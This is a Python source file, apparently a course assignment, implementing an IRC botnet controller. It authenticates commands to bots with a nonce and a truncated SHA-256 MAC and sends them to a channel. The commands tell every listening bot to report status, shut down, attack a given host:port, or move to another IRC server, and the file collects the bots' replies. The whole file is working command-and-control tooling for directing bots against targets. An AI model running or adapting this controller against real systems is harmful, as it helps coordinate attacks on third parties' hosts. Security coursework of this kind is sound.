import argparse
import socket
import select
import time
from random import randint
from hashlib import sha256

nonces = set()


def dbg(*args, **kwargs):
    if not dbg.enabled:
        return
    print(dbg.prefix, *args, **kwargs)


dbg.prefix = "dbg:"
dbg.enabled = False


# Parses command line arguments.
def parse_args():
    parser = argparse.ArgumentParser(
        prog="controller", description="IRC controller for bots"
    )
    parser.add_argument("host", help="host:port of the IRC server")
    parser.add_argument("channel", help="IRC channel (e.g., #test)")
    parser.add_argument("secret", help="shared secret for bot authentication")
    parser.add_argument("-d", "--debug", action="store_true")
    return parser.parse_args()


def sep_args(args):
    if ":" not in args.host:    # Error checking for incorrect input for host. 
        print(f"Wrong format friend, {args.host} is: <hostname>:<port>")
        exit(-1)

    # Separating the hostname:port argument so it's easy to connect to it when needed.
    hostname, port_str = args.host.split(":")
    port = int(port_str)

    return hostname, port, args.channel, args.secret


def generate_nonce():
    while True:
        nonce = str(randint(0, 1000000))    # Generate our nonce, which is a random integer between 0 and 1000000.
        if nonce not in nonces:
            nonces.add(nonce)               # Only use unique nonces, and although we'd run out at some point, this is still a pretty
            return nonce                    # high number and a safe bet that it won't be an issue for the scope of this assignment.


def send_cmd(sock, channel, command, secret):
    # Same as cmd_auth for ircbot, but since it's not authenticating just sending, the name was changed.
    nonce = generate_nonce()
    mac = sha256((nonce + secret).encode()).hexdigest()[:8]
    msg = f"{nonce} {mac} {command}"
    sock.sendall(f"PRIVMSG {channel} :{msg}\r\n".encode())
    dbg(f"Sent: {msg}")


def get_replies(sock, channel, prefix, timeout=5.0):    # Listening for replies from bots in the given channel.
    replies = []
    buf = ""
    end_time = time.time() + timeout         #accuracy

    while True:
        remaining = end_time - time.time()  # Recalculate on each loop so select() gets an accurate timeout.
        if remaining <= 0:
            break

        ready = select.select([sock], [], [], remaining)

        if not ready[0]:    # Timed out with no data, so we're done collecting replies.
            break

        data = sock.recv(4096)

        if not data:        # Empty recv means the server closed the connection on us.
            print("Disconnected from server.")
            exit(-1)

        buf += data.decode(errors="ignore")

        while "\n" in buf:      # Processing all complete lines in the buffer, leaving any partial line for the next recv.
            line, buf = buf.split("\n", 1)
            line = line.strip()
            if not line:
                continue

            if line.startswith("PING"):         # Respond to PING.
                sock.sendall(f"PONG {line.split()[1]}\r\n".encode())
                continue

            if f"PRIVMSG {channel}" in line:    # Extract PRIVMSG text from the channel.
                try:
                    msg = line.split(" :", 1)[1]
                    if msg.startswith(prefix):      # Only keep lines that are replies to our specific command.
                        replies.append(msg)
                        dbg(f"Got reply: {msg}")
                except IndexError:
                    continue

    return replies


def execute_command(cmd, sock, channel, secret):
    args = cmd.strip().split()

    if not args:        # Ignore empty inputs, like if the user just hit enter.
        return

    command_name = args[0]

    if command_name == "quit":
        print("Bye bye lil sebastian!")
        sock.close()
        exit(0)

    elif command_name == "status":
        send_cmd(sock, channel, "status", secret)
        print("     Waiting 5s for replies...")

        replies = get_replies(sock, channel, "-status")
        bots = [(r.split()[1], r.split()[2]) for r in replies if len(r.split()) >= 3]   # Take the nickname and command count
                                                                                        # from each reply.
        print(f"     Result: {len(bots)} bots discovered.")

        if bots:
            print("     " + ", ".join(f"{nick} ({count})" for nick, count in bots))

    elif command_name == "shutdown":
        send_cmd(sock, channel, "shutdown", secret)
        print("     Waiting 5s for replies...")

        replies = get_replies(sock, channel, "-shutdown")
        nicks = [r.split()[1] for r in replies if len(r.split()) >= 2]      # Get all bots' nicknames so we can shut them down.

        print(f"     Result: {len(nicks)} bots shut down.")
        if nicks:
            print("     " + ", ".join(nicks))

    elif command_name == "attack":
        if len(args) != 2 or ":" not in args[1]:
            print("Usage: attack <hostname>:<port>")
            return
        
        send_cmd(sock, channel, f"attack {args[1]}", secret)
        print("     Waiting 5s for replies...")

        replies = get_replies(sock, channel, "-attack")
        ok, failed = [], []         # Keeping lists for bots that could and couldn't attack for our print message.
        
        for r in replies:
            parts = r.split(None, 3)
            if len(parts) < 3:
                continue
            if parts[2] == "OK":
                ok.append(parts[1])
            elif parts[2] == "FAIL":
                err = parts[3].strip() if len(parts) > 3 else "unknown"
                failed.append((parts[1], err))

        print(f"{len(ok)} bots attacked successfully: {', '.join(ok) if ok else ''}")
        print(f"{len(failed)} bots failed to attack:")

        for nick, err in failed:
            print(f"     {nick}: {err}")

    elif command_name == "move":
        if len(args) != 2 or ":" not in args[1]:
            print("Usage: move <hostname>:<port>")
            return
        
        send_cmd(sock, channel, f"move {args[1]}", secret)
        print("     Waiting 5s for replies...")

        replies = get_replies(sock, channel, "-move")
        nicks = [r.split()[1] for r in replies if len(r.split()) >= 2]      # Again, we only really want the nicknames for the bots
                                                                            # we're about to move.
        print(f"{len(nicks)} bots moved: {', '.join(nicks) if nicks else ''}")

    else:
        print(f"Unknown command: {command_name}")
        dbg(f"Unknown command: {command_name}")


# Making irc connection easy.
def irc_connect(host, port, channel, nickname="controller"):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((host, port))

    sock.sendall(f"NICK {nickname}\r\n".encode())
    sock.sendall(f"USER {nickname} 0 * :controller\r\n".encode())
    sock.sendall(f"JOIN {channel}\r\n".encode())

    print(f"Connected to {host}:{port} and joined {channel}")

    return sock


def main():
    # Get all arguments and separate them into their respective variables. 
    args = parse_args()
    dbg.enabled = args.debug
    host, port, channel, secret = sep_args(args)

    try:    # Connect controller to the server.
        sock = irc_connect(host, port, channel)
    except Exception as e:
        print(f"Failed to connect: {e}")
        exit(-1)

    while True:
        try:    # Allow input in the CLI as standard input (keep allowing till the user decides to leave).
            cmd = input("cmd> ").strip()

        except KeyboardInterrupt:
            print("\nBye bye lil sebastian.")
            sock.close()
            break

        except Exception as e:
            print(f"Error: {e}")
            sock.close()
            break

        execute_command(cmd, sock, channel, secret)     # Execute whatever command that is entered (or send appropriate responses).


if __name__ == "__main__":
    main()